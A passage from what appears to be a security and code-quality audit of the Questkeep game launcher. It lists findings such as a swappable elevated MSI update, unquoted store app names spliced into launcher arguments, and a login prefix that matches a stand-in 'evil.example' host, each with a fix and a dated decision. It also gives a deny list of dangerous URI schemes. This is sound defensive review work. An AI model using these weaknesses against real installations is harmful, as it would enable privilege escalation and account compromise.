  which also runs `.exe`, `.bat` and `.lnk`. `commands.rs:880-920`, `cli_server.rs:289-298`,
  `core/manual.rs:50`. Fix: open the install folder only if `is_dir()`; for manuals, allow only
  document extensions.
  - **Decision (2026-12-10):** as proposed: the install folder opens only when it is a folder; manuals open only as document types (pdf, txt, html, md, images), anything else is shown in the file manager.
- **L2** The elevated MSI update can be swapped in `%TEMP%` during the 60 s before it runs.
  `src-tauri/src/updates.rs:337-359, 428-431`. Fix: write the SHA-256 into the script and check
  it with `Get-FileHash` before `Start-Process`.
  - **Decision (2026-12-10):** as proposed: the update script checks the installer's SHA-256 before starting it.
- **L3** Heroic and Epic pass app names from `installed.json` unquoted into Legendary arguments
  (`launch {app_name}`). `stores/heroic/src/lib.rs:148-151`, `stores/epic/src/lib.rs:844-845`.
  Fix: validate against `[A-Za-z0-9_-]`.
  - **Decision (2026-12-10):** as proposed: app names must match `[A-Za-z0-9_-]`; others are skipped with a log line.
- **L4** The VDF parser recurses with no depth limit, so a crafted `localconfig.vdf` overflows the
  stack. `stores/steam/src/vdf.rs:223-251`. Fix: `MAX_DEPTH`, as `meta/blob.rs` does.
  - **Decision (2026-12-10):** as proposed: depth limit 64 and a fuzz test.
- **L5** The Amazon login capture prefix `https://www.amazon.com` has no trailing `/`, so it also
  matches `amazon.com.evil.example` (PKCE limits the impact). `stores/amazon/src/account.rs:43,
  63-69`. Fix: compare the parsed host.
  - **Decision (2026-12-10):** as proposed: compare the parsed host.
- **L6** Amazon gets the raw `MachineGuid` as `device_serial` (privacy).
  `stores/amazon/src/account.rs:272-290`. Fix: send a salted hash.
  - **Decision (2026-12-10):** send `SHA-256("questkeep-amazon" + MachineGuid)`, cut to 32 hex characters. Users already signed in are unaffected; the next sign-in registers a new device entry at Amazon.
- **L7** `read_script_file` reads any path, and with `connect-src https:` any script in the main
  webview can send it anywhere. `commands.rs:2093`. Fix: accept only the path the dialog returned,
  and narrow `connect-src`.
  - **Decision (2026-12-10):** both. `read_script_file` reads only a path the file dialog just returned, and `connect-src` drops `https:` (as DECISIONS says: connections stay local). Extensions that need a web API go through a plugin store with declared hosts; the plugin API docs and wiki say so.
- **L8** Processes are ended by PID, which can be reused. `core/platform/close.rs:43-62`. Fix:
  terminate through the `ProcessRef` handle.
  - **Decision (2026-12-10):** as proposed: end processes through the `ProcessRef` handle.
- **L9** The YouTube iframe has no `sandbox` attribute. `TrailerCard.tsx:133`.
  - **Decision (2026-12-10):** as proposed: `sandbox` and `referrerpolicy` on the trailer iframe.
- **L10** Store image URLs are accepted over plain `http://` (GOG, Epic, Steam, Amazon), while
  Battle.net and Meta require https.
  - **Decision (2026-12-10):** as proposed: upgrade `http://` store image URLs to https or drop them, through one store-api helper.

### Resources / performance
- **L11** A stalled `qk watch` client: every event is still cloned into its unbounded channel.
  `cli_server.rs:74-92, 180-198`. Fix: `sync_channel` plus `try_send`.
  - **Decision (2026-12-10):** as proposed: a queue of 1,000 events per watch client; a client that stops reading is dropped.
- **L12** The pipe server accepts 256 MiB request lines, has no connection cap, and gives no
  timeout before `hello`. `ipc/transport/mod.rs:23`, `cli_server.rs:53, 103`.
  - **Decision (2026-12-10):** as proposed: 4 MiB requests (256 MiB responses), 32 connections, a 10 s timeout until hello.
- **L13** Each Add game option click starts its own 10-minute polling thread.
  `commands.rs:451-464`.
  - **Decision (2026-12-10):** as proposed: one watcher per store; another click extends it.
- **L14** The tracker writes a heartbeat every 2 s (the watcher every 30 s).
  `launcher/mod.rs:724`.
  - **Decision (2026-12-10):** as proposed: a heartbeat every 30 s. A crash loses up to 30 s of the session's playtime.
- **L15** `settings()` re-reads and parses `settings.json` at 41 call sites, and the
  read-modify-write pairs can lose updates. `settings.rs:587-643`. Fix: a cached `RwLock` and
  updates through a closure.
  - **Decision (2026-12-10):** as proposed: settings cached behind a lock, changes through one `update` call. Hand edits of `settings.json` while the app runs have no effect (documented).
- **L16** `scan_categories` runs inside `record_all`, so a plugin's HTTP blocks user edits.
  `library.rs:1849, 1903`.
  - **Decision (2026-12-10):** as proposed: fetch the categories before the recording turn.
- **L17** Small items:
  - `tx.execute` inside loops in `upsert_imported`; use `prepare_cached`;
  - dynamic SQL evicts the 16-slot statement cache;
  - one `GameRemoved` event per id;
  - `Launcher.active` is never pruned;
  - the achievements cache is never cleaned up.
  - **Decision (2026-12-10):** as proposed: `prepare_cached` in the loops, one `GamesRemoved` event per batch, finished sessions pruned, and a removed game's achievements cache deleted. Dynamic SQL evicting the statement cache is left as it is.
- **L18** `LoginSetup::new` leaks up to 512 KB with `Box::leak` on every plugin load, and "Watch
  source" leaks on each save. `plugins/access.rs:105, 155`.
  - **Decision (2026-12-10):** as proposed: login scripts owned by the loaded plugin (`Arc`), not leaked.
- **L19** Plugin stores stay instantiated with grown memory for the whole session. The plugin
  clock ticks 10×/s forever, and the slot mutex is held through a 120 s scan. `wasm.rs:139`.
  - **Decision (2026-12-10):** the epoch ticker runs only while a plugin call is in progress. Instances stay loaded (caches stay warm). A scan blocking quick calls is left for now.
- **L20** Script output is O(n²) per run. `ui/src/lib/scriptRun.ts:67-85`.
  - **Decision (2026-12-10):** as proposed: a running total and output batched per animation frame.
- **L21** Fetching full games just to count or slice them:
  - ScriptDialog hint, CommandBar recents and search, GamePicker, CombinePicker.
  - Fix: `countGames`, and a `limit` in `GameQuery`.
  - **Decision (2026-12-10):** as proposed: `countGames` for counts, and an optional `limit` in `GameQuery` (also in `qk --json` and MCP, as an added field).
- **L22** `plainGroups` is eager, and `<For>` over `allGroups` rebuilds every group row on refresh.
  `store.ts:370`, `GroupList.tsx:91`.
  - **Decision (2026-12-10):** as proposed: `plainGroups` computed on demand, and index-keyed group rows.
- **L23** UI module copies and per-plugin `queues` maps are never freed on plugin reload.
  `extensions/host.ts:62`, `pluginThemes.ts:344`.
  - **Decision (2026-12-10):** as proposed: per-plugin maps pruned on unload, and a late `activate()` ignored. Old module copies stay (a browser limit).
- **L24** Steam: a new `ureq::Agent` per request, a global mutex held across network calls, and no
  negative cache. Xbox: XSTS re-minted for each achievements call. Battle.net: `read_busy` retries
  `NotFound`. `steam/src/web.rs:32, 209-229, 280-300`, `xbox/src/account.rs:604-616`,
  `battlenet/src/lib.rs:288-299`.
  - **Decision (2026-12-10):** as proposed (Steam agent, lock and misses; Xbox XSTS cache; Battle.net `NotFound`).

### Correctness / quality
- **L25** `apply_pending_restore` is not crash-safe when it runs again, and can delete the
  restored data. `backup.rs:486-591`. Fix: a step journal; never clear `replaced/` unless the last
  swap finished.
  - **Decision (2026-12-10):** as proposed: a step journal, and `replaced/` is cleared only after a finished swap.
- **L26** Two quick tray clicks can open two popups (`OPEN` is set late).
  `tray-popup/src/window.rs:116-157, 307-309`.
  - **Decision (2026-12-10):** as proposed: mark the popup as opening before starting its thread.
- **L27** Native-code hygiene:
  - COM is initialized per menu icon and never uninitialized (`tray-popup/src/render.rs:308`);
  - uxtheme is loaded by ordinal with no version gate (`window.rs:1137-1176`);
  - a panic in the window procedure aborts the app (`window.rs:700`);
  - `unsafe` blocks without SAFETY comments (`core/platform/shortcut.rs:364-430`).
  - **Decision (2026-12-10):** as proposed: a COM guard per popup thread, uxtheme looked up once with a version gate, `catch_unwind` in every window procedure. SAFETY comments are done (`c8d2303`).
- **L28** ✔ The NSIS PATH hook breaks on an apostrophe in the install path.
  `src-tauri/windows/hooks.nsh:11`. `updates.rs:421` already has the right `quote()`.
  - **Decision (2026-12-10):** as proposed: the install folder passed through an environment variable, and the exit code checked.
- **L29** Smaller bugs:
  - ✔ `sweep.mjs` cleans `target/agent`, but the hidden instance builds into `target/hidden`
    (also in AGENTS.md);
  - CI builds don't use `--locked`;
  - one failed Epic catalog batch aborts the whole owned scan (`epic/src/account.rs:280-287`);
  - `split_path` drops any first segment starting with `@` (`plugin_files.rs:63`);
  - `websearch.rs:138` runs its second replace over the already-inserted query;
  - `store_compiled` deletes by prefix, so it can delete another file's cache.
  - **Decision (2026-12-10):** as proposed: `sweep.mjs` cleans `target/hidden`, the Epic batch error is skipped, `split_path` drops only `@<digits>`, and `store_compiled` deletes its exact file. `--locked` (`95b6c99`) and the search template (`19b0abe`) are done.
- **L30** Duplication and size:
  - five copies of percent-encoding (`auth::url_encode` exists);
  - a copied `http_agent` in GOG;
  - `plausible_amazon_code` duplicates `auth::plausible_code`;
  - `SteamAccount` repeats `WebAccount`;
  - two hand-written protobuf readers;
  - drag-to-reorder copied four times, without `pointercancel`;
  - very large files: `library.rs` (4,660 lines), `images/fetcher.rs` (2,066), `store.ts` (2,010),
    `EditGameDialog.tsx` (1,571), `DetailsPanel.tsx` (1,415).
  - **Decision (2026-12-10):** deduplicate and split now, as a refactoring pass before the fixes: shared helpers in `questkeep-store-api` and one UI drag helper, then split `library.rs`, `images/fetcher.rs`, `store.ts`, `EditGameDialog.tsx` and `DetailsPanel.tsx` by area.

## Info
- **I1** Plugin JavaScript has full `invoke()` and the app's rights (by design, warned in the UI).
  CSP and HTML sanitizing are therefore the real boundary for everything in the main webview.
  - **Decision (2026-12-10):** keep by design. The L7 and M15 hardening limit what a bad extension can send out or hide. Revisit if third-party extensions grow.
- **I2** Start links run installed entries without asking (by design: the browser asks first, and
  a UUID is needed).
  - **Decision (2026-12-10):** keep by design.
- **I3** Signing out never revokes tokens or the Amazon device registration at the store.
  - **Decision (2026-12-10):** best-effort revoke on sign-out: call the store's revoke or deregister endpoint where one exists (Amazon device deregistration, OAuth revocation), log failures, and forget locally either way.
- **I4** `AccountSession::refresh_locked` holds the session mutex during a network call of up to
  30 s (intentional; `status()` waits meanwhile).
  - **Decision (2026-12-10):** `status()` reads a small snapshot kept outside the lock, so the UI never waits on a refresh. Refreshes stay serialized.
- **I5** The release profile keeps no PDB, so crash dumps can't be symbolized. Consider shipping
  the PDB as a release artifact.
  - **Decision (2026-12-10):** release builds write PDBs (the exe stays stripped). The release workflow attaches `questkeep.pdb` and `qk.pdb` to the GitHub release, not to the installers.
- **I6** The installers have no Authenticode signature, so SmartScreen warns on install.
  - **Decision (2026-12-10):** stay unsigned. The README explains the SmartScreen warning.
- **I7** Duplicate dependency versions (3× `zbus` on Linux, 5× `windows-sys`), mostly forced by
  upstream crates.
  - **Decision (2026-12-10):** accept. Almost all duplicates are transitive (`windows-sys` 0.61 from about 25 crates, 0.60 from `keyring`); our own crates follow Dependabot.
- **I8** User theme CSS can leave its scope with escaped braces (`userThemes.ts:196`; harmless,
  since only the active theme is in the page). `plugin_id("user--x")` gives an invalid id
  (`user_themes.rs:162`).
  - **Decision (2026-12-10):** fix both: theme exports always get a valid plugin id (trim dashes, fall back to `theme`), and the brace check skips CSS escapes and comments.
- **I9** The Unix socket claim has small races between two starts
  (`ipc/transport/unix.rs:25-52`).
  - **Decision (2026-12-10):** fix: claim the socket under a lock file, and delete it on quit only while it is still ours (same inode).

---

## Fixes that affect plugins

*Added 2026-12-10.* Checked against the plugins cloned next to this repository: BSManager,
CurseForge, Modrinth, Prism Launcher, RecompLauncher, Up next and the plugin template. All five
store plugins declare `filesystem: read` and `registry: read`. Only Modrinth declares an http host
(`api.modrinth.com`). No plugin uses write folders, secrets or a sign-in.

### Breaks as planned: H2

CurseForge, Modrinth and RecompLauncher return image URLs on hosts they do not declare:

| Plugin | Image host | Declared hosts | Where |
|---|---|---|---|
| CurseForge | `media.forgecdn.net` | none | `src/instances.rs:302, 371`, `src/lib.rs:131` |
| Modrinth | `cdn.modrinth.com` and gallery URLs | `api.modrinth.com` | `src/lib.rs:189, 362` |
| RecompLauncher | `recompstore.com` (from the launcher's catalog file) | none | `src/recomp.rs:462, 476, 491` |

- Modrinth's AGENTS.md says outright that Questkeep fetches those image URLs itself.
- With the host check, these plugins keep their local files but lose the artwork from those
  hosts.
- H2 is still the plugin finding that matters most. All five store plugins can read the data
  folder by design, and image URLs are the one way that data can leave the PC around the
  declared hosts.

**Release order:**

1. Add the image hosts to each plugin's `permissions.http`, or to a new `images` list that the
   install dialog shows separately, and release the plugins.
2. Then turn on the check in the app.

A new host keeps a plugin update out of "Update all", so each user approves it once.
RecompLauncher's catalog may name hosts other than `recompstore.com`; the tests only show that
one. Check a real catalog file before choosing its list.

### Break only if fixed the obvious way

**M1:**
- CurseForge (`curseforge://launch-game?…`), Modrinth (`modrinth://launch/instance/…`) and
  RecompLauncher (`recomplauncher://game/…`) start games through their own URI schemes.
- An allowlist of the built-in stores' schemes would stop all three from launching.
- Instead, refuse the dangerous kinds: `file:`, `search-ms:`, `ms-*` handlers other than the
  needed settings pages, UNC paths, and strings without a scheme. Or let plugins declare their
  schemes in the manifest (`permissions.launcher.uriSchemes`) and list them at install.

**M3:**
- All plugin store icons, like the built-in ones, use `currentColor` to follow the theme. An
  `<img src="data:…">` cannot inherit it, so the icons would turn black on dark themes.
- Sanitize with DOMPurify's SVG profile instead, and forbid `<style>`, `<image>` and
  `<foreignObject>`. None of the current plugin icons use them.

**H1:**
- No plugin has a write folder or a read mount into the data folder. The template's default
  `~/Games` passes the check.
- The `filesystem: read` drive mounts contain the data folder (accepted in DECISIONS "Plugin
  trust"). If the new mount check also covered them, all five store plugins would stop loading.
  Apply it to `read`, `folders` and folder defaults only.

### Need testing, expected to keep working

- **M11:** limits on memories, tables and table elements must be generous. Load the five
  `provider.wasm` builds before choosing the numbers.
- **M9 / M10:** Modrinth runs its current-schema query first and falls back to the old schema
  when that query fails (`src/lib.rs:126-132`).
  - Today each failure copies the whole Modrinth database first. Copying only on a locked
    database makes that faster and changes nothing else.
  - The queries are small, so the time and byte limits leave them alone.
- **L19:** all five store plugins keep in-memory caches (`RefCell` app paths, Modrinth's fetched
  projects). Unloading idle instances means detecting again and refetching. That costs more work
  and more Modrinth API calls, but breaks nothing.

### No effect

- **M13:** no plugin keeps secrets or write folders, so only the new warning changes.
- **M14:** no writable mounts.
- **M15:** no `url()` in plugin themes or styles.
- **L7:** Up next calls only `list_providers`, `launch_game`, `install_game`,
  `completion_settings` and `set_completion_status`, and no fix restricts those.

## Recurring patterns → candidate conventions

These came up in more than one area. Each could become a rule in `AGENTS.md` and, where possible,
a lint in `pnpm check`.

| # | Pattern | Findings | Convention | Enforcement |
|---|---|---|---|---|
| 1 | Data opened or run by a system handler without one checked gate | H6, M1, M2, L1, L3 | All URIs, paths and launch targets go through one checked helper per kind (`open_uri` with a scheme allowlist; `PlayAction::uri` built from scheme + validated id; placeholders expanded per argument). | clippy `disallowed-methods` in `clippy.toml` for `tauri_plugin_opener::…::open_path`/`open_url`, `platform::open_uri` and `Command::raw_arg` outside the helper module |
| 2 | A permission is checked at one entry point only | H1, H2, M14 | Every plugin mount and URL goes through one policy type (`MountPolicy`, `PluginUrl` newtype built only through `check_url`). | Type system: constructors private to the policy module |
| 3 | Data spliced into another language by string replacement | H6, L28, L29 (websearch) | Never build code (PowerShell, cmd, JS, SQL) by `format!` or `replace`; pass data as arguments, environment variables or a tested quoting helper (`updates.rs::quote`). | Review rule; grep check for `.replace("__` in `pnpm check` |
| 4 | `innerHTML` with outside markup | M3 | Only one `SafeSvg` component may set `innerHTML`, and it sanitizes. | oxlint `no-restricted-syntax` on JSX `innerHTML`, with an allow-list |
| 5 | Whole-table helpers used for single rows | H4, H5, M23, L21 | DB reads take an id set; a function that reads everything says so in its name (`*_all`). Lists use a slim DTO. | Review rule |
| 6 | Multi-step writes without a transaction | M22, L15 | More than one mutating DB call per user action runs in `Database::transaction`. | Review rule plus the helper |
| 7 | I/O or long work while holding the DB lock or recording turn | M21, L16, L24 | No network or file copies inside `conn()` scopes or `record_*` closures. | Debug assertion in `conn()` that warns when the guard is held for more than 100 ms |
| 8 | New FK columns without indexes | M17 | Every `REFERENCES` child column gets an index. | Migration test using `pragma_foreign_key_list` and `pragma_index_list` |
| 9 | Unbounded inputs: no byte, depth or time budget | M9, M10, M24, L4, L11, L12 | Every parser has `MAX_DEPTH`; every host function and download has a deadline and a byte cap; channels are bounded. | `disallowed-methods = ["std::sync::mpsc::channel"]`; fuzz tests for parsers |
| 10 | Fallback or retry on "any error" | M10, L24 | Match the error kind before retrying or falling back. | Review rule |
| 11 | Solid reactivity with fresh objects | M25, M26 | Resource sources and `on()` keys are primitives, or memos get an explicit `equals`. | Custom grep check for `createResource(() => [` and `({` |
| 12 | Resources without error handling | M27 | Every fetcher catches or the component reads `.error`; an app-level `ErrorBoundary`. | `safeResource` helper |
| 13 | Unsafe without justification, raw init/teardown pairs, panicking FFI callbacks | L27 | RAII guards (`Com`, `Library`, `OwnedHandle`); `catch_unwind` in every `extern "system"` body. | clippy `undocumented_unsafe_blocks`, `multiple_unsafe_ops_per_block`; `disallowed-methods` on `CoInitializeEx`, `LoadLibraryW`, `CloseHandle` outside guards |
| 14 | Secrets and actions in CI | H3, M5–M8 | Step-scoped secrets, Environments with branch rules, SHA pins, no `secrets: inherit`. | `zizmor` or `actionlint` in CI |
| 15 | Duplicated helpers across stores | L30 | Shared helpers live in `questkeep-store-api` (encoding, HTTP agent, code checks, https-only image URLs). | `disallowed-methods` on `ureq::Agent::config_builder` outside store-api |
| 16 | `Box::leak` for convenience | L18 | No leaking outside startup statics. | `disallowed-methods = ["std::boxed::Box::leak"]` |

## Checked and sound

- **Store auth:** tokens live in the keyring only (refresh token, id, name), and access tokens stay
  in memory. Secrets are redacted in `Debug` impls and logs. Every HTTP client has a timeout, and
  TLS verification is never disabled. ureq caps bodies and drops auth headers on redirect. Capture
  matching is strict, PKCE uses OS randomness, and paged APIs have caps and loop detection.
- **Foreign databases:** opened read-only, and copies go to fresh temp folders. The Steam
  collections writer backs up first and replaces the file atomically.
- **Pipe:** a protected DACL (user and SYSTEM only, no AppContainer), `PIPE_REJECT_REMOTE_CLIENTS`
  and `FILE_FLAG_FIRST_PIPE_INSTANCE`. The Unix socket is 0600.
- **Links:** `questkeep://` takes strict UUIDs, rejects unknown actions, and cannot uninstall or
  install.
- **Sign-in windows:** https only with a domain allowlist; remote origins get no IPC.
- **`qkplugin:` scheme:** main window only, enabled plugins only, canonicalized paths, `nosniff`.
- **Plugin install:** zip slip and symlinks are handled, the size budget counts real bytes, and
  staging, commit and rollback work. The id regex is applied everywhere. WASI gets no env, stdio or
  sockets. Plugin HTTP has redirects off, a 16 MB cap and a 20 s timeout. Epoch deadlines work.
- **Core:** downloads are capped at 20 MB with magic-byte checks, and cover file names are
  UUID-based. Migrations are append-only with a copy first. Open sessions are recovered at start.
  The process probe refreshes only what it needs. The event bus uses weak references, and the
  caches have TTLs or caps.
- **UI:** grid, list and details views are virtualized. Every observer and listener is cleaned
  up. Stale responses are dropped. Markdown goes through DOMPurify. Links are limited to
  http(s)/mailto/tel. The AGENTS.md UI rules (no `title` tooltips, no literal colors) are kept.
- **Native code:** handles are released by guards on every path. The tray popup's Direct2D
  resources are thread-confined and freed when it closes. `unsafe_code = "deny"` is set at
  workspace level.
- **CI:** `contents: read` by default, no `pull_request_target`, no `${{ github.event.* }}` in
  `run:`, and the release checks that `main` did not move during the build.
